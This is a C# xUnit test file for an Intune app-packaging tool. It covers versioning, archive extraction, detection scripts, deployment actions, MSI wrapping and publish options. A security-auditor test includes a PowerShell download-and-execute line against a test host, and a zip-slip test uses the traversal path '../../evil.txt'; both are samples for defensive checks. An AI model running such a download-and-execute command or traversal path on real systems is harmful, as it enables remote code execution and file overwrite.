using System;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Text;
using System.Text.Json;
using System.Xml.Linq;
using J365.IntunePSApp.Core;
using Xunit;

namespace J365.IntunePSApp.Tests;

/// <summary>
/// 3.0.8: Defender Shield (Authenticode signing, static/PSScriptAnalyzer auditing, anti-false-positive hardening),
/// PSAppDeployToolkit 4.2 .7z &amp; offline suite support, WiX Portable-to-MSI wrapper, composite Registry+File
/// detection, 5 new enterprise actions (23 total), parallel Intune upload + Exclusion Group + Uninstall intent +
/// Delivery Optimization + enforceSignatureCheck, 250+ curated apps, 5 Starter Kits and 20 Proactive Remediations.
/// </summary>
public class Release308Tests
{
    [Fact]
    public void Version_manifest_and_W11_25H2_are_consistent()
    {
        Assert.Contains("W11_25H2", PackageBuilder.MinimumOsOptions);
        string root = Repo.Root;
        Assert.NotNull(root);
        string csproj = File.ReadAllText(Path.Combine(root, "src", "IntunePSApp", "IntunePSApp.csproj"));
        string manifest = File.ReadAllText(Path.Combine(root, "src", "IntunePSApp", "app.manifest"));
        Assert.Contains("<Version>3.0.8</Version>", csproj);
        Assert.Contains("<CETCompat>true</CETCompat>", csproj);
        Assert.Contains("<Deterministic>true</Deterministic>", csproj);
        Assert.Contains("version=\"3.0.8.0\"", manifest);
    }

    [Fact]
    public void Anti_false_positive_invariants_hold_across_source_and_embedded_scripts()
    {
        string sandbox = PackageBuilder.EmbeddedText("Sandbox-Test.ps1");
        string publish = PackageBuilder.EmbeddedText("Publish-ToIntune.ps1");
        Ps.AssertParses(sandbox);
        Ps.AssertParses(publish);
        Assert.True(Ps.IsAscii(sandbox));
        Assert.True(Ps.IsAscii(publish));

        // Never tamper with Windows Smart App Control / CI policies inside embedded scripts.
        Assert.DoesNotContain("VerifiedAndReputablePolicyState", sandbox);
        Assert.DoesNotContain("CiTool.exe", sandbox);

        // No EncodedCommand anywhere in source code.
        string srcRoot = Path.Combine(Repo.Root, "src", "IntunePSApp");
        foreach (var file in Directory.GetFiles(srcRoot, "*.cs", SearchOption.AllDirectories)
                     .Where(f => !f.Contains(@"\obj\") && !f.Contains(@"\bin\") && !f.Contains("/obj/") && !f.Contains("/bin/")))
        {
            string txt = File.ReadAllText(file);
            if (Path.GetFileName(file) == "SecurityAuditor.cs") continue; // rule regex names it to detect it
            Assert.DoesNotContain("-EncodedCommand", txt, StringComparison.OrdinalIgnoreCase);
            Assert.DoesNotContain("ping -n 2 127.0.0.1", txt, StringComparison.OrdinalIgnoreCase);
        }
    }

    [Fact]
    public void Psadt_release_parser_supports_4_2_7z_and_excludes_ZeroConfig()
    {
        const string json = """
        [
          {
            "tag_name": "4.2.0-rc2",
            "prerelease": true,
            "draft": false,
            "assets": [
              { "name": "PSAppDeployToolkit_Template_v4_ZeroConfig_4.2.0-RC2.7z", "browser_download_url": "https://example.test/zc.7z" },
              { "name": "PSAppDeployToolkit_Template_v4_4.2.0-RC2.7z", "browser_download_url": "https://example.test/v4.7z" }
            ]
          },
          {
            "tag_name": "4.1.8",
            "prerelease": false,
            "draft": false,
            "assets": [
              { "name": "PSAppDeployToolkit_Template_v4.zip", "browser_download_url": "https://example.test/v4.zip" }
            ]
          }
        ]
        """;

        var stable = ToolsService.ParsePsadtReleases(json, includePrerelease: false);
        Assert.NotNull(stable);
        Assert.Equal("4.1.8", stable.Value.Version);
        Assert.EndsWith("v4.zip", stable.Value.Url);

        var preview = ToolsService.ParsePsadtReleases(json, includePrerelease: true);
        Assert.NotNull(preview);
        Assert.Equal("4.2.0-rc2", preview.Value.Version);
        Assert.EndsWith("v4.7z", preview.Value.Url);
    }

    [Fact]
    public void ArchiveHelper_extracts_zip_and_blocks_zip_slip()
    {
        using var tmp = new TempFolder();
        string zipPath = Path.Combine(tmp.Path, "sample.zip");
        using (var za = ZipFile.Open(zipPath, ZipArchiveMode.Create))
        {
            var e = za.CreateEntry("sub/hello.txt");
            using var sw = new StreamWriter(e.Open(), Encoding.UTF8);
            sw.Write("ok-308");
        }
        string outDir = Path.Combine(tmp.Path, "out");
        ArchiveHelper.ExtractToDirectory(zipPath, outDir);
        Assert.Equal("ok-308", File.ReadAllText(Path.Combine(outDir, "sub", "hello.txt")));

        Assert.Throws<InvalidDataException>(() => ArchiveHelper.ResolveSafePath(Path.GetFullPath(outDir) + Path.DirectorySeparatorChar, "../../evil.txt"));
    }

    [Fact]
    public void Composite_File_and_ProductCode_detection_scripts_parse_and_close_handles()
    {
        var sFile = Fakes.Settings();
        sFile.DetectionMethod = "File";
        sFile.DetectionFilePath = @"%ProgramFiles%\Contoso\app.exe";
        string detFile = ScriptGenerator.DetectionScript(sFile);
        Ps.AssertParses(detFile);
        Assert.True(Ps.IsAscii(detFile));
        Assert.Contains("$fv.ProductVersion", detFile);
        Assert.Contains("$base.Close()", detFile);

        var sCode = Fakes.Settings("MSI");
        sCode.DetectionMethod = "ProductCode";
        sCode.MsiProductCode = "{11111111-2222-3333-4444-555555555555}";
        string detCode = ScriptGenerator.DetectionScript(sCode);
        Ps.AssertParses(detCode);
        Assert.Contains("OpenSubKey('SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\' + $ProductCode)", detCode);

        var sComp = Fakes.Settings();
        sComp.DetectionMethod = "RegistryAndFile";
        sComp.DetectionNamePattern = "Contoso*";
        sComp.DetectionFilePath = @"%ProgramFiles%\Contoso\app.exe";
        string detComp = ScriptGenerator.DetectionScript(sComp);
        Ps.AssertParses(detComp);
        Assert.Contains("Test-Path -LiteralPath $FilePath -PathType Leaf", detComp);
        Assert.Contains("$dn -like $NamePattern", detComp);
    }

    [Fact]
    public void New_five_enterprise_actions_validate_and_render_clean_PowerShell()
    {
        Assert.True(ActionCatalog.All.Count >= 23);
        var s = Fakes.Settings();
        s.ExtraFiles.Add(@"C:\Src\corp.cer");
        s.ExtraFiles.Add(@"C:\Src\CorpSans.ttf");
        s.Actions.Add(new PackageAction { Type = "AddFirewallRule", Phase = "PostInstall", Params = { ["Name"] = "Contoso HTTPS", ["Direction"] = "Inbound", ["Action"] = "Allow", ["Protocol"] = "TCP", ["Port"] = "443" } });
        s.Actions.Add(new PackageAction { Type = "RemoveFirewallRule", Phase = "PostUninstall", Params = { ["Name"] = "Contoso HTTPS" } });
        s.Actions.Add(new PackageAction { Type = "InstallCertificate", Phase = "PreInstall", Params = { ["Source"] = "corp.cer", ["Store"] = "TrustedPublisher" } });
        s.Actions.Add(new PackageAction { Type = "InstallFont", Phase = "PostInstall", Params = { ["Source"] = "CorpSans.ttf", ["DisplayName"] = "Corp Sans" } });
        s.Actions.Add(new PackageAction { Type = "RemoveAppxPackage", Phase = "PreInstall", Params = { ["PackagePattern"] = "*Contoso.Store*" } });

        foreach (var a in s.Actions) Assert.Empty(ActionCatalog.Validate(a));
        string script = ScriptGenerator.DeployScript(Fakes.Template, s, "setup.exe");
        Ps.AssertParses(script);
        Assert.Contains("New-NetFirewallRule -DisplayName 'Contoso HTTPS'", script);
        Assert.Contains("Remove-NetFirewallRule -DisplayName 'Contoso HTTPS'", script);
        Assert.Contains("Import-Certificate -FilePath $j365Cert -CertStoreLocation 'Cert:\\LocalMachine\\TrustedPublisher'", script);
        Assert.Contains("Corp Sans (TrueType)", script);
        Assert.Contains("Remove-AppxProvisionedPackage", script);
    }

    [Fact]
    public void SecurityAuditor_flags_risky_patterns_and_passes_clean_PSADT_scripts()
    {
        var clean = SecurityAuditor.AuditScriptText(ScriptGenerator.DeployScript(Fakes.Template, Fakes.Settings(), "setup.exe"));
        Assert.False(clean.HasErrors);
        Assert.Equal(100, clean.Score);

        var risky = SecurityAuditor.AuditScriptText("Invoke-Expression (New-Object Net.WebClient).DownloadString('https://x.test/a.ps1')\nSet-ItemProperty 'HKCU:\\Software\\Test' -Name X -Value 1", "System");
        Assert.True(risky.HasErrors);
        Assert.True(risky.Score < 70);
        Assert.Contains(risky.Findings, f => f.RuleId == "J365-SEC001");
        Assert.Contains(risky.Findings, f => f.RuleId == "J365-SEC004");
        Assert.Contains(risky.Findings, f => f.RuleId == "J365-SEC006");
    }

    [Fact]
    public void MsiWrapperBuilder_produces_deterministic_UpgradeCode_and_valid_WiX_xml()
    {
        var g1 = MsiWrapperBuilder.DeterministicUpgradeCode("Jornada 365", "Portable Tool");
        var g2 = MsiWrapperBuilder.DeterministicUpgradeCode("jornada 365", "portable tool");
        var g3 = MsiWrapperBuilder.DeterministicUpgradeCode("Jornada 365", "Other Tool");
        Assert.Equal(g1, g2);
        Assert.NotEqual(g1, g3);
        Assert.Equal("2.4.10", MsiWrapperBuilder.NormalizeMsiVersion("v2.4.10-beta"));

        using var tmp = new TempFolder();
        tmp.File("tool.exe", "MZ");
        tmp.File(@"sub\config.json", "{}");
        string xml = MsiWrapperBuilder.BuildWxsXml(new MsiWrapperBuilder.WrapperOptions
        {
            AppName = "Portable Tool",
            Publisher = "Jornada 365",
            Version = "1.2.3",
            MainExeRelativePath = "tool.exe",
            CreateStartMenuShortcut = true,
            CreateDesktopShortcut = true,
            Is64Bit = true
        }, tmp.Path);

        var doc = XDocument.Parse(xml);
        Assert.Contains(g1.ToString("D").ToUpperInvariant(), xml);
        Assert.Contains("StartMenuShortcut", xml);
        Assert.Contains("DesktopShortcut", xml);
        Assert.NotNull(doc.Root);
    }

    [Fact]
    public void Intune_publish_options_and_BatchManifest_support_new_308_controls()
    {
        string publish = PackageBuilder.EmbeddedText("Publish-ToIntune.ps1");
        Assert.Contains("-ExcludeGroupId", publish);
        Assert.Contains("-DeliveryOptimizationPriority", publish);
        Assert.Contains("-EnforceSignatureCheck", publish);
        Assert.Contains("exclusionGroupAssignmentTarget", publish);
        Assert.Contains("ForEach-Object -ThrottleLimit 4 -Parallel", publish);

        var opt = new PublishOptions
        {
            TenantId = "contoso.onmicrosoft.com",
            ClientId = "11111111-2222-3333-4444-555555555555",
            AssignIntent = "uninstall",
            AssignTo = "Group",
            GroupId = "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee",
            ExcludeGroupId = "99999999-8888-7777-6666-555555555555",
            DeliveryOptimizationPriority = "foreground",
            EnforceSignatureCheck = true
        };
        Assert.Null(IntunePublisher.Check(opt));
        string args = IntunePublisher.Arguments(@"C:\Pkg\Publish-ToIntune.ps1", opt);
        Assert.Contains("-AssignIntent uninstall", args);
        Assert.Contains("-ExcludeGroupId 99999999-8888-7777-6666-555555555555", args);
        Assert.Contains("-DeliveryOptimizationPriority foreground", args);
        Assert.Contains("-EnforceSignatureCheck", args);

        using var tmp = new TempFolder();
        string kitPath = Path.Combine(tmp.Path, "test.j365batch.json");
        var bo = new BatchOptions { CompanyName = "Contoso", Publish = true, IfExists = "Supersede", SupersedenceType = "Replace", AssignIntent = "required", AssignTo = "Group", GroupId = opt.GroupId, ExcludeGroupId = opt.ExcludeGroupId, SignScripts = true };
        BatchPackager.SaveManifest(kitPath, new[] { new BatchItem(new CatalogApp { Id = "7zip.7zip", Name = "7-Zip" }, null) }, bo, "Test Kit");
        var loaded = BatchPackager.LoadManifest(kitPath);
        Assert.True(loaded.Publish);
        Assert.True(loaded.SignScripts);
        Assert.Equal("Supersede", loaded.IfExists);
        Assert.Equal("Replace", loaded.SupersedenceType);
        Assert.Equal(opt.ExcludeGroupId, loaded.ExcludeGroupId);
    }

    [Fact]
    public void Curated_catalog_Starter_Kits_and_20_Proactive_Remediations_are_valid()
    {
        string root = Repo.Root;
        var curated = JsonSerializer.Deserialize<CuratedFile>(File.ReadAllText(Path.Combine(root, "catalog", "curated.json"), Encoding.UTF8), Json.Options);
        Assert.NotNull(curated?.Apps);
        Assert.True(curated.Apps.Count >= 240, $"Expected >= 240 curated apps, got {curated.Apps.Count}");

        var kits = RemediationsService.LoadStarterKits(Path.Combine(root, "assets", "kits"));
        Assert.True(kits.Count >= 5);
        foreach (var k in kits) Assert.True(k.AppCount >= 5);

        var rems = RemediationsService.LoadRemediations(Path.Combine(root, "assets", "remediations"));
        Assert.Equal(20, rems.Count);
        foreach (var r in rems)
        {
            Assert.True(File.Exists(r.DetectPath), r.DetectPath);
            Assert.True(File.Exists(r.RemediatePath), r.RemediatePath);
            string d = File.ReadAllText(r.DetectPath);
            string m = File.ReadAllText(r.RemediatePath);
            Assert.True(Ps.IsAscii(d), r.DetectScript);
            Assert.True(Ps.IsAscii(m), r.RemediateScript);
            Ps.AssertParses(d);
            Ps.AssertParses(m);
        }
    }

    [Fact]
    public void Automated_Package_Tests_script_is_pure_ASCII_and_parses()
    {
        string testScript = PackageBuilder.BuildPackageTestsScript(Fakes.Settings(), new BuildResult());
        Assert.True(Ps.IsAscii(testScript));
        Ps.AssertParses(testScript);
        Assert.Contains("PackageHashManifest.json", testScript);
    }
}
